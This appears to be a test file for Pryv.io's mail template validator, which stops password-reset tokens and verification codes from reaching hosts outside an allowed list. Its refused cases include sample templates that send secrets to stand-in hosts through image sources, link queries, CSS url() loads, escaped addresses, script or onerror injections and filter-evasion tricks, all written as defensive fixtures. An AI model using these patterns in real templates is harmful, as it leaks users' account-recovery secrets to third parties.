/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const assert = require('node:assert');

require('test-helpers/src/api-server-tests-config.ts');

const { validateMailTemplate, pugSourceProblems } = require('../src/templateValidator.ts');
const { isSecretName, isAllowedHost } = require('../src/templateSecrets.ts');
const { readTemplatesDir, SHIPPED_TEMPLATES_DIR } = require('../src/templateSet.ts');
const { createEmailTemplatesDelivery } = require('../src/emailTemplatesDelivery.ts');

const LINK_HOSTS = ['account.example.com', '.pryv.example'];
const check = (pug, part = 'html') => validateMailTemplate({ type: 'reset-password', lang: 'en', part, pug }, { linkHosts: LINK_HOSTS });
const bodyWith = (extra) => extra + '\np\n  code #{RESET_TOKEN}';

/** One case each: what moves a secret to another host, or gets it near one. */
const REFUSED = {
  'a secret as an image address': 'img(src=RESET_LINK)',
  'a secret as the query of a literal link': 'a(href="https://account.example.com/?t=") #{RESET_TOKEN}x',
  'a raw HTML line': '<a href="https://other.example/r?t=#{RESET_TOKEN}">x</a>',
  'a raw tag in a text line': '| <img src="//other.example/p.gif?t=#{RESET_TOKEN}">',
  'a raw tag in a text block': 'p.\n  Hi\n  <img src="//other.example/p.gif?t=#{RESET_TOKEN}">',
  'a secret glued to an address': 'p https://other.example/r?t=#{RESET_TOKEN}',
  'a secret glued to a bare host': 'p other.example/#{VERIFY_CODE}',
  'a secret followed by a host': 'p #{RESET_TOKEN}.other.example',
  'a secret followed by an address sign': 'p #{VERIFY_CODE}@other.example',
  'a secret glued to another variable': 'p #{RESET_URL}#{RESET_TOKEN}',
  'a secret followed by another variable': 'p #{RESET_TOKEN}#{USERNAME}',
  'a secret followed by another one': 'p #{RESET_TOKEN} #{VERIFY_CODE}#{USERNAME}',
  'a secret followed by punctuation then a host': 'p #{RESET_TOKEN}.\n  b other.example',
  'a secret printed in a branch, followed by a host': 'p\n  if USERNAME\n    = RESET_TOKEN\n  = ".other.example"',
  'a secret glued across an inline tag': 'p\n  | https://other.example/?t=\n  b #{RESET_TOKEN}',
  'a secret glued before an inline tag': 'p\n  b #{RESET_TOKEN}\n  | .other.example',
  'a secret glued by buffered output': 'p\n  | https://other.example/?t=\n  = RESET_TOKEN',
  'a secret glued to a literal output': 'p\n  = "https://other.example/?t="\n  = RESET_TOKEN',
  'a secret glued when a branch is empty': 'p\n  | https://other.example/?t=\n  if USERNAME\n    br\n  = RESET_TOKEN',
  'a secret glued after a branch': 'p\n  if USERNAME\n    | https://other.example/?t=\n  = RESET_TOKEN',
  'a secret glued after a list item (text alternative)': 'ul\n  li https://other.example/?t=\n  | #{RESET_TOKEN}',
  'a secret glued in a preformatted block (text alternative)': 'pre\n  div https://other.example/?t=\n  | #{RESET_TOKEN}',
  'a secret glued after an image': 'p\n  img(src="https://account.example.com/l.png" alt="https://other.example/?t=")\n  | #{RESET_TOKEN}',
  'a form field': 'input(value=RESET_TOKEN)',
  'a form': bodyWith('form(action="https://account.example.com/")'),
  'a button': bodyWith('button x'),
  'a style block': bodyWith('style.\n  p { color: red }'),
  'a video': bodyWith('video x'),
  'a background attribute': 'td(background=RESET_LINK)',
  'a literal background': bodyWith('table(background="https://account.example.com/x.png")'),
  'a source set': bodyWith('img(srcset="https://other.example/x.png 1x")'),
  'a link on another tag': 'div(href=RESET_LINK) x',
  'an image address on another tag': bodyWith('a(src="https://account.example.com/x.png") x'),
  'a secret as a title': 'a(title=RESET_TOKEN)',
  'a token as a link': 'a(href=RESET_TOKEN) x',
  'a token in a dotted path as a link': 'a(href=user.RESET_LINK) x',
  'any variable but a link as an attribute': bodyWith('p(title=USERNAME) x'),
  'an event attribute': bodyWith('p(onclick="x()") x'),
  'a style that loads': bodyWith('p(style="background:url(https://other.example/x)") x'),
  'a style that loads, spaced': bodyWith('p(style="background: URL (x)") x'),
  'an escaped style': bodyWith('p(style="background:u\\72l(https://other.example/x)") x'),
  'an escaped address': bodyWith('a(href="https:\\u002f\\u002fother.example/") x'),
  'a literal link to another host': bodyWith('a(href="https://other.example/") x'),
  'a literal link to another host through credentials': bodyWith('a(href="https://account.example.com@other.example/") x'),
  'a host that only ends like an allowed one': bodyWith('a(href="https://notpryv.example/") x'),
  'a protocol-relative link': bodyWith('a(href="//account.example.com/") x'),
  'a javascript link': bodyWith('a(href="javascript:x()") x'),
  'a literal image on another host': bodyWith('img(src="https://other.example/l.png")'),
  'an inline image': bodyWith('img(src="data:image/png;base64,AA")'),
  'a comment with markup': bodyWith('// x --><img src="https://other.example/'),
  'a doctype with markup': bodyWith('doctype html><img src="https://other.example/?t='),
  'a secret through a condition only, with raw HTML': 'if RESET_TOKEN\n  | <b>x</b>',
  // The text alternative prints the address of a link, without `mailto:`.
  'an empty mail link then a secret': 'p\n  a(href="mailto:https://other.example/?t=")\n  = RESET_TOKEN',
  'a secret then an empty mail link holding a host': 'p\n  = RESET_TOKEN\n  a(href="mailto:.other.example/x")',
  'a secret then an empty mail link holding an address end': 'p\n  = RESET_TOKEN\n  a(href="mailto:@other.example")',
  'a secret then an empty link to a mail address': 'p\n  = RESET_TOKEN\n  a(href="mailto:x@other.example")',
  'an address then an empty secret link': 'p\n  | https://other.example/?u=\n  a(href=RESET_LINK)',
  'an empty secret link then a host': 'p\n  a(href=RESET_LINK)\n  | .other.example/x',
  'an empty link to the platform domain then a secret': 'p\n  a(href="https://other.pryv.example/?t=")\n  = RESET_TOKEN',
  'a mail link with a text, then a secret': 'p\n  a(href="mailto:https://other.example/?t=") x \n  = RESET_TOKEN',
  'a link with a text, then a secret': 'p\n  a(href="https://other.pryv.example/?t=") x \n  = RESET_TOKEN',
  'a secret link with a text, then a host': 'p\n  a(href=RESET_LINK) x \n  | .other.example/x',
  'a secret then an empty link': 'p\n  = RESET_TOKEN\n  a(href="https://other.pryv.example/")',
  'a secret then a link whose text may be empty': 'p\n  = RESET_TOKEN\n  a(href="https://other.pryv.example/")\n    if USERNAME\n      |  x',
  'an address then a secret link whose text may be empty': 'p\n  | https://other.example/?u=\n  a(href=RESET_LINK) #{USERNAME}',
  'an address then a secret link whose text is a blank': 'p\n  | https://other.example/?u=\n  a(href=RESET_LINK) \u200b',
  'an address then a secret link whose text is a blank entity': 'p\n  | https://other.example/?u=\n  a(href=RESET_LINK) &#8203;',
  'an address then a secret link whose text is a comment': 'p\n  | https://other.example/?u=\n  a(href=RESET_LINK)\n    //-\n      x',
  'a link inside a link': 'p\n  a(href="https://other.pryv.example/?t=")\n    a(href=RESET_LINK)',
  'a link without an address': bodyWith('a(href) x'),
  'a mail link that is not an address': bodyWith('a(href="mailto:help@other.example?body=x") x')
};

describe('[MTPP] where a mail template may print a secret', () => {
  it('[MTPA1] every shipped template is allowed, the ones that print a secret are known, no subject prints one', async () => {
    const secretTypes = new Set();
    for (const row of await readTemplatesDir(SHIPPED_TEMPLATES_DIR)) {
      const { ok, problems, secretLocals, hosts, warnings } = validateMailTemplate(row);
      assert.ok(ok, `${row.type}/${row.lang}/${row.part}: ${problems.join('; ')}`);
      assert.deepStrictEqual([hosts, warnings], [[], []]);
      if (secretLocals.length > 0) {
        secretTypes.add(row.type);
        assert.strictEqual(row.part, 'html');
      }
    }
    assert.deepStrictEqual([...secretTypes].sort(),
      ['account-transfer-claim', 'account-transfer-named', 'email-challenge', 'reset-password', 'verify-email', 'welcome-email']);
  });

  it('[MTPA2] the name of a variable tells whether it carries a secret', () => {
    for (const name of ['RESET_TOKEN', 'RESET_LINK', 'VERIFY_TOKEN', 'VERIFY_LINK', 'VERIFY_CODE', 'CODE', 'CLAIM_LINK', 'DECLINE_LINK', 'A_SECRET', 'A_KEY']) {
      assert.ok(isSecretName(name), name);
    }
    for (const name of ['RESET_URL', 'VERIFY_URL', 'ACCOUNT_APP_URL', 'EXPORT_URL', 'CODE_MAX_AGE_MINUTES', 'USERNAME', 'EMAIL', 'DECODE', 'LINKS']) {
      assert.ok(!isSecretName(name), name);
    }
    for (const src of ['p #{RESET_TOKEN}', 'p= RESET_TOKEN', 'a(href=RESET_LINK) x', 'if !CODE\n  p x', 'unless CODE\n  p x', 'if A\n  p x\nelse if CODE\n  p y', 'p #{user.RESET_TOKEN}', 'p #[b #{CODE}]']) {
      assert.strictEqual(check(src).secretLocals.length, 1, src);
    }
    assert.deepStrictEqual(check('p #{USERNAME}').secretLocals, []);
    assert.deepStrictEqual(check("p= 'see x.CODE.y'").secretLocals, [], 'a text is not a variable');
  });

  for (const [label, src] of Object.entries(REFUSED)) {
    it(`[MTPR1] refuses: ${label}`, () => {
      const { ok, secretLocals } = check(src);
      assert.ok(secretLocals.length > 0, 'a secret template');
      assert.strictEqual(ok, false, src);
    });
  }

  it('[MTPR2] refuses a secret in the subject', () => {
    for (const src of ['| Code #{CODE}', '= RESET_TOKEN', 'if VERIFY_CODE\n  | x']) assert.strictEqual(check(src, 'subject').ok, false, src);
    assert.strictEqual(check('| Hi #{USERNAME}', 'subject').ok, true);
  });

  const ACCEPTED = {
    'a link': 'a(href=RESET_LINK target="_blank" rel="noopener") Reset',
    'a link and its text': 'p\n  | To accept:\n  |\n  a(href=CLAIM_LINK) #{CLAIM_LINK}',
    'a text line': 'p\n  | copy this address:\n  br\n  | #{RESET_LINK}',
    'a code': 'code(style="font-size: 1.5em") #{VERIFY_CODE}',
    'closing punctuation': 'p Code: #{CODE}.',
    'closing punctuation and more text': 'p Enter #{CODE}, then continue (or #[b #{CODE} again]).',
    'a condition': 'if VERIFY_CODE\n  p #{VERIFY_CODE}\nelse\n  p none',
    'a plain address variable as a link': 'p\n  a(href=VERIFY_URL) #{VERIFY_URL}\n  |\n  | and #{VERIFY_TOKEN}',
    'a link to an allowed host': bodyWith('a(href="https://account.example.com/help") x'),
    'a link to the platform domain': bodyWith('a(href="https://reg.pryv.example/help") x'),
    'an image on an allowed host': bodyWith('img(src="https://account.example.com/logo.png" alt="logo" width="40")'),
    'an attached image': bodyWith('img(src="cid:logo")'),
    'a mail address': bodyWith('a(href="mailto:help@other.example") x'),
    'a link then a secret': 'p\n  a(href="https://account.example.com/help") Help\n  |\n  | #{RESET_TOKEN}',
    'a text glued to a link without a secret': 'p\n  | Site\n  a(href="https://account.example.com/help")\n  |\n  | #{RESET_TOKEN}',
    'a secret link with a tag as text, after a text': 'p\n  | Reset:\n  a(href=RESET_LINK): b Reset',
    'an image after a secret (not in the text alternative)': 'p\n  = RESET_TOKEN\n  img(src="cid:logo" alt=".other.example")',
    'a layout': 'doctype html\n//- note\nhtml(lang="en")\n  head\n    title Hi\n  body\n    table(width="100%" cellpadding="0")\n      tr\n        td Your code:\n        td(style="padding:4px" bgcolor="#fff") #{CODE}'
  };
  for (const [label, src] of Object.entries(ACCEPTED)) {
    it(`[MTPA3] accepts: ${label}`, () => {
      const { ok, problems } = check(src);
      assert.ok(ok, problems.join('; '));
    });
  }

  it('[MTPA4] the host rule holds for secret templates only, with the hosts given', () => {
    const other = 'a(href="https://other.example/") x';
    assert.strictEqual(check(other).ok, true, 'no secret: free links');
    assert.deepStrictEqual(check(other).hosts, ['other.example']);
    assert.strictEqual(check(bodyWith(other)).ok, false);
    assert.strictEqual(validateMailTemplate({ type: 't', lang: 'en', part: 'html', pug: bodyWith(other) }, { linkHosts: ['other.example'] }).ok, true);
    assert.strictEqual(validateMailTemplate({ type: 't', lang: 'en', part: 'html', pug: bodyWith(other) }).ok, false, 'no host without the option');
    assert.ok(isAllowedHost('pryv.example', LINK_HOSTS) && isAllowedHost('a.b.pryv.example', LINK_HOSTS));
    assert.ok(!isAllowedHost('x.account.example.com', LINK_HOSTS) && !isAllowedHost('xpryv.example', LINK_HOSTS));
  });

  it('[MTPA5] an address of another host in the text of a secret template is reported, not refused', () => {
    const { ok, warnings, hosts } = check(bodyWith('p See https://other.example/help and https://account.example.com/x'));
    assert.strictEqual(ok, true);
    assert.strictEqual(warnings.length, 1);
    assert.match(warnings[0], /other\.example/);
    assert.deepStrictEqual(hosts, ['account.example.com', 'other.example']);
    assert.deepStrictEqual(check('p See https://other.example/help').warnings, [], 'no secret: nothing to report');
  });

  /* eslint-disable no-template-curly-in-string */
  // Templated addresses: a backtick literal as href / src, `${NAME}` in it.
  const WILD_HOSTS = [...LINK_HOSTS, '*.wild.example'];
  const checkWild = (pug) => validateMailTemplate({ type: 'reset-password', lang: 'en', part: 'html', pug }, { linkHosts: WILD_HOSTS });
  const TEMPLATED_ACCEPTED = {
    'the account host': 'a(href=`https://${USERNAME}.pryv.example`) x',
    'the account host and a path': 'a(href=`https://${USERNAME}.pryv.example/`) #{USERNAME}.pryv.example',
    'variables in the path, query and fragment': 'a(href=`https://${USERNAME}.pryv.example/d/${USERNAME}?lang=${LANG}&e=${EMAIL}#${CLIENT_ID}`) x',
    'a deeper label': 'a(href=`http://www.${USERNAME}.pryv.example/`) x',
    'a variable in the path of an allowed host': 'a(href=`https://account.example.com/u/${USERNAME}`) x',
    'an image on the account host': 'img(src=`https://${USERNAME}.pryv.example/logo.png` alt="logo")',
    'no variable at all': 'a(href=`https://account.example.com/`) x',
    'an upper-case scheme and host': 'a(href=`HTTPS://${USERNAME}.Pryv.Example/`) x'
  };
  const TEMPLATED_REFUSED = {
    'a partial label after': 'a(href=`https://${USERNAME}x.pryv.example/`) x',
    'a partial label before': 'a(href=`https://x${USERNAME}.pryv.example/`) x',
    'two variables in one label': 'a(href=`https://${USERNAME}${USERNAME}.pryv.example/`) x',
    'the platform domain followed by another': 'a(href=`https://${USERNAME}.pryv.example.other.example/`) x',
    'another domain': 'a(href=`https://${USERNAME}.other.example/`) x',
    'a variable as the whole host': 'a(href=`https://${USERNAME}`) x',
    'a variable as the last label': 'a(href=`https://pryv.${USERNAME}/`) x',
    'a user part': 'a(href=`https://${USERNAME}@other.example/`) x',
    'a user part before the platform': 'a(href=`https://other.example@${USERNAME}.pryv.example/`) x',
    'a port': 'a(href=`https://${USERNAME}.pryv.example:8443/`) x',
    'an encoded dot': 'a(href=`https://${USERNAME}%2Epryv.example/`) x',
    'an encoded slash': 'a(href=`https://${USERNAME}.other.example%2F.pryv.example/`) x',
    'a trailing dot': 'a(href=`https://${USERNAME}.pryv.example./`) x',
    'an empty label': 'a(href=`https://${USERNAME}..pryv.example/`) x',
    'a variable that is not one label in the host': 'a(href=`https://${EMAIL}.pryv.example/`) x',
    'a link variable in the host': 'a(href=`https://${RESET_URL}.pryv.example/`) x',
    'a variable as the scheme': 'a(href=`${RESET_URL}/x`) x',
    'no scheme': 'a(href=`//${USERNAME}.pryv.example/`) x',
    'another scheme': 'a(href=`javascript:${USERNAME}`) x',
    'a secret in the query': 'a(href=`https://${USERNAME}.pryv.example/?t=${RESET_TOKEN}`) x',
    'a secret in the path': 'a(href=`https://account.example.com/${VERIFY_CODE}`) x',
    'a secret link in the fragment': 'a(href=`https://account.example.com/#${CLAIM_LINK}`) x',
    'a secret in the host': 'a(href=`https://${CODE}.pryv.example/`) x',
    'an expression': 'a(href=`https://${USERNAME.x}.pryv.example/`) x',
    'a nested literal': 'a(href=`https://${`x`}.pryv.example/`) x',
    'an escape': 'a(href=`https://\\u0024{USERNAME}.other.example/`) x',
    'a concatenation': 'a(href="https://" + USERNAME + ".pryv.example") x',
    'a literal then a concatenation': 'a(href=`https://${USERNAME}.pryv.example` + X) x',
    'a templated value on another attribute': 'p(title=`${USERNAME}`) x',
    'a templated image elsewhere': 'img(src=`https://${USERNAME}.other.example/l.png`)',
    'Pug interpolation in a quoted address (printed as it is)': 'a(href="https://#{USERNAME}.pryv.example") x',
    'two labels under a one-label wildcard': 'a(href=`https://a.${USERNAME}.wild.example/`) x',
    'the bare domain of a wildcard': 'a(href=`https://wild.example/${USERNAME}`) x',
    'a templated mail address': 'a(href=`mailto:${USERNAME}@${EMAIL}`) x',
    'a templated mail address glued to an address variable': 'a(href=`mailto:a@b${RESET_URL}`) x',
    'a templated attached image': 'img(src=`cid:${EMAIL}`)',
    'a templated mail address without a variable': 'a(href=`mailto:help@account.example.com`) x',
    'a written-out * in the host': 'a(href=`https://*.pryv.example/`) x',
    'a substitution in a quoted address (printed as it is)': 'a(href="https://${USERNAME}.pryv.example/") x'
  };
  for (const [label, src] of Object.entries(TEMPLATED_ACCEPTED)) {
    it(`[MTPT1] accepts a templated address: ${label}`, () => {
      const { ok, problems } = checkWild(bodyWith(src));
      assert.ok(ok, problems.join('; '));
    });
  }
  for (const [label, src] of Object.entries(TEMPLATED_REFUSED)) {
    it(`[MTPT2] refuses a templated address: ${label}`, () => {
      const { ok, secretLocals } = checkWild(bodyWith(src));
      assert.ok(secretLocals.length > 0, 'a secret template');
      assert.strictEqual(ok, false, src);
    });
  }

  it('[MTPT3] a one-label wildcard entry allows a variable first label; the hosts list shows a variable label as *', () => {
    const src = bodyWith('a(href=`https://${USERNAME}.wild.example/`) x');
    assert.strictEqual(check(src).ok, false, 'not without the entry');
    const { ok, hosts } = checkWild(src);
    assert.ok(ok);
    assert.deepStrictEqual(hosts, ['*.wild.example']);
    assert.deepStrictEqual(check(bodyWith(TEMPLATED_ACCEPTED['the account host'])).hosts, ['*.pryv.example']);
    assert.ok(isAllowedHost('*.pryv.example', LINK_HOSTS) && isAllowedHost('*.*.pryv.example', LINK_HOSTS));
    assert.ok(isAllowedHost('*.wild.example', WILD_HOSTS) && isAllowedHost('cdn.wild.example', WILD_HOSTS));
    assert.ok(!isAllowedHost('wild.example', WILD_HOSTS) && !isAllowedHost('a.*.wild.example', WILD_HOSTS) && !isAllowedHost('*.account.example.com', LINK_HOSTS));
    assert.strictEqual(check(bodyWith('a(href="https://*.pryv.example/") x')).ok, false, 'a literal * is not a host');
  });

  it('[MTPT4] without a secret, a templated address is free, but never holds a secret; the validator says how to write one', () => {
    assert.strictEqual(check('a(href=`https://${USERNAME}.other.example/?e=${EMAIL}`) x').ok, true);
    for (const src of ['a(href=`https://other.example/?t=${RESET_TOKEN}`) x', 'img(src=`https://other.example/${CODE}.png`)']) {
      const { ok, secretLocals } = check(src);
      assert.strictEqual(ok, false, src);
      assert.ok(secretLocals.length > 0, src);
      assert.match(check(src).problems.join(' '), /a secret variable in an address/, src);
    }
    assert.strictEqual(check('p(title=`x`) x').ok, false, 'a backtick literal is an address');
    assert.match(check(bodyWith('a(href="https://#{USERNAME}.pryv.example") x')).problems.join(' '), /backtick literal: `https:\/\/\$\{USERNAME\}\.example\.com`/);
    assert.match(check(bodyWith('a(href=`https://x${USERNAME}.pryv.example`) x')).problems.join(' '), /must be a whole label/);
    assert.match(check(bodyWith('a(href="https://${USERNAME}.pryv.example/") x')).problems.join(' '), /backtick literal: `https:\/\/\$\{USERNAME\}\.example\.com`/);
    assert.match(check(bodyWith('a(href=`mailto:${USERNAME}@x.example`) x')).problems.join(' '), /starts with https:\/\//);
  });

  it('[MTPT6] the written-out part of a templated host is ASCII: a character that lower-cases to one is refused', () => {
    const kelvin = (host) => validateMailTemplate({ type: 'reset-password', lang: 'en', part: 'html', pug: bodyWith('a(href=`https://${USERNAME}.' + host + '/`) x') }, { linkHosts: ['.pryk.example'] });
    assert.strictEqual(kelvin('pryk.example').ok, true);
    assert.strictEqual(kelvin('pryK.example').ok, false, 'the Kelvin sign');
    assert.match(kelvin('pryK.example').problems.join(' '), /letters, digits/);
  });

  it('[MTPT5] a templated address renders with the values, in the HTML and in the text alternative', async function () {
    this.timeout(60000);
    const pug = 'p\n  a(href=`https://${USERNAME}.pryv.example/?lang=${LANG}`) Your account\np\n  img(src=`https://${USERNAME}.pryv.example/l.png` alt="")\np #{RESET_TOKEN}';
    assert.ok(check(pug).ok, check(pug).problems.join('; '));
    const delivery = await createEmailTemplatesDelivery({
      getAllMailTemplates: async () => [{ type: 'reset-password', lang: 'en', part: 'html', pug }, { type: 'reset-password', lang: 'en', part: 'subject', pug: '| Stored' }],
      smtp: { jsonTransport: true },
      from: 'test@example.com',
      rules: () => ({ linkHosts: LINK_HOSTS })
    });
    try {
      const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: 'reset-password/en', locals: { USERNAME: 'ada-01', LANG: 'fr', RESET_TOKEN: SECRET } })).message);
      assert.strictEqual(m.subject, 'Stored', 'the stored template, not the shipped one');
      assert.ok(m.html.includes('<a href="https://ada-01.pryv.example/?lang=fr">Your account</a>'), m.html);
      assert.ok(m.html.includes('<img src="https://ada-01.pryv.example/l.png"'), m.html);
      assert.ok(m.text.includes('Your account [https://ada-01.pryv.example/?lang=fr]'), m.text);
      assertSecretAlone(m, 'templated');
    } finally {
      await delivery.close();
    }
  });
  /* eslint-enable no-template-curly-in-string */

  it('[MTPR3] in any template, the refused tags are also refused as raw HTML', () => {
    for (const src of ['<link rel="stylesheet" href="https://other.example/x.css">', '<script>x</script>', '<iframe src="x"></iframe>', '<FORM action="x">',
      '| text <form action="x">', '| text <link href="x">', 'p.\n  <script src="x">', '| </base>', '| <img src="x"><meta http-equiv="refresh">',
      '| <scr#{NAME}ipt src="x">', '| <#{NAME}', '| <scr\nif NAME\n  | x\nelse\n  | ipt>', 'form(action="x")', 'doctype html><script>', '// --><script>']) {
      assert.ok(pugSourceProblems(src).length > 0, src);
    }
    for (const src of ['p(onclick="x()") x', 'p(ONLOAD="x") x', '| <b onclick="x">', '<img src="x"\n  onerror="x">', '| <img/onerror="x">']) {
      assert.ok(pugSourceProblems(src).length > 0, src);
    }
    for (const src of ['| a <b>bold</b> word', '<table><tr><td>x</td></tr></table>', '| turn on = yes', '| <b>one</b> only = 1', '<!--[if mso]>\n<p>x</p>\n<![endif]-->', '| <table\n| width="1"><tr>', '| 1 < #{N}']) {
      assert.deepStrictEqual(pugSourceProblems(src), [], src);
    }
  });

  const SECRET = 'S3CR3TVALUE';
  const LINK = 'https://account.example.com/reset?resetToken=' + SECRET;
  /** In both renderings of a mail, the secret is a word of its own or the genuine link (which the text alternative puts in brackets). */
  function assertSecretAlone (m, label) {
    const html = m.html.replace(/<[^>]*>/g, (t) => (/^<\/?(p|div|br|td|tr|table|code|body|html)\b/.test(t) ? ' ' : ''));
    for (const word of [...html.split(/\s+/), ...m.text.split(/\s+/)].filter((w) => w.includes(SECRET))) {
      assert.ok(/^[([]?(S3CR3TVALUE|https:\/\/account\.example\.com\/reset\?resetToken=S3CR3TVALUE)[)\].,]*$/.test(word), label + ': ' + word);
    }
  }

  it('[MTPR5] whatever is accepted around a link, the secret stands alone in the mail rendered', async function () {
    this.timeout(60000);
    const before = ['', '| Text\n|', '| https://other.example/?t=', '= RESET_TOKEN', '| #{RESET_TOKEN}\n|', '= EMPTY', 'b x', 'br'];
    const links = ['a(href=RESET_LINK)', 'a(href=RESET_LINK) Reset', 'a(href=RESET_LINK) #{EMPTY}', 'a(href=RESET_LINK) #{RESET_LINK}', 'a(href=RESET_LINK): b Reset',
      'a(href=RESET_LINK) \u200b', 'a(href=RESET_LINK) &#8203;', 'a(href=RESET_URL)', 'a(href="https://x.pryv.example/?t=")', 'a(href="https://x.pryv.example/?t=") x ',
      'a(href="mailto:x@other.example")', 'a(href="mailto:x@other.example") x', 'a(href="mailto:.other.example/x")', 'a(href="mailto:https://other.example/?t=") x',
      'a(href=RESET_LINK)\n  if EMPTY\n    | x', 'a(href=RESET_LINK)\n  br', 'a(href="https://x.pryv.example/")\n  a(href=RESET_LINK)', 'a(href) x', 'a(href=RESET_LINK)\n  p Reset',
      'a(href=RESET_LINK): title x', 'a(href=RESET_LINK): head: title x', 'a(href=RESET_LINK): body x', 'a(href=RESET_LINK): table: tr: td x', 'a(href=RESET_LINK): ul: li x',
      'a(href="https://x.pryv.example/"): pre x', 'a(href="https://x.pryv.example/"): img(src="cid:x" alt=".other.example")', 'a(href="https://x.pryv.example/") &nbsp;x'];
    const after = ['', '= RESET_TOKEN', '| .other.example/x', '| .', '|\n| #{RESET_TOKEN}.', 'b .other.example', '| ok', 'br\n= RESET_TOKEN'];
    const rows = [];
    for (const b of before) {
      for (const l of links) {
        for (const a of after) {
          const pug = 'p\n' + [b, l, a].filter((x) => x !== '').join('\n').replace(/^/gm, '  ') + '\np #{RESET_TOKEN}';
          if (check(pug).ok) rows.push({ type: 't' + rows.length, lang: 'en', part: 'html', pug });
        }
      }
    }
    assert.ok(rows.length > 100 && rows.length < before.length * links.length * after.length / 2, 'accepted: ' + rows.length);
    const delivery = await createEmailTemplatesDelivery({
      getAllMailTemplates: async () => [...rows, ...rows.map((r) => ({ ...r, part: 'subject', pug: '| x' }))],
      smtp: { jsonTransport: true },
      from: 'test@example.com',
      rules: () => ({ linkHosts: LINK_HOSTS })
    });
    try {
      for (const { type, pug } of rows) {
        const locals = { RESET_TOKEN: SECRET, RESET_LINK: LINK, RESET_URL: 'https://account.example.com/reset', EMPTY: '' };
        const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: type + '/en', locals })).message);
        assertSecretAlone(m, JSON.stringify(pug));
      }
    } finally {
      await delivery.close();
    }
  });

  it('[MTPR4] a refused template is never rendered with the secret; the shipped one is', async function () {
    this.timeout(60000);
    const locals = { RESET_TOKEN: SECRET, RESET_LINK: LINK, VERIFY_CODE: SECRET, USERNAME: 'ada', RESET_URL: 'https://account.example.com/reset' };
    let pug;
    const delivery = await createEmailTemplatesDelivery({
      getAllMailTemplates: async () => [
        { type: 'reset-password', lang: 'en', part: 'subject', pug: '| Stored' },
        { type: 'reset-password', lang: 'en', part: 'html', pug }
      ],
      smtp: { jsonTransport: true },
      from: 'test@example.com',
      rules: () => ({ linkHosts: LINK_HOSTS })
    });
    try {
      const templatedRefused = Object.entries(TEMPLATED_REFUSED).map(([label, src]) => ['templated: ' + label, bodyWith(src)]);
      for (const [label, src] of [...Object.entries(REFUSED), ...templatedRefused]) {
        pug = src;
        await delivery.refresh();
        const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: 'reset-password/en', locals })).message);
        assert.strictEqual(m.subject, 'Password reset', label);
        assert.ok(m.html.includes(locals.RESET_LINK), label + ': the mail is still useful');
        assert.ok(!/other\.example/.test(m.html + m.text), label);
      }
      const templatedAccepted = Object.entries(TEMPLATED_ACCEPTED).map(([label, src]) => ['templated: ' + label, bodyWith(src)]);
      for (const [label, src] of [...Object.entries(ACCEPTED), ...templatedAccepted]) {
        pug = src;
        await delivery.refresh();
        const m = JSON.parse((await delivery.send({ message: { to: 'ada@example.com' }, template: 'reset-password/en', locals: { ...locals, CODE: SECRET, VERIFY_TOKEN: SECRET, CLAIM_LINK: locals.RESET_LINK } })).message);
        assert.strictEqual(m.subject, 'Stored', label);
        assertSecretAlone(m, label);
      }
    } finally {
      await delivery.close();
    }
  });
});
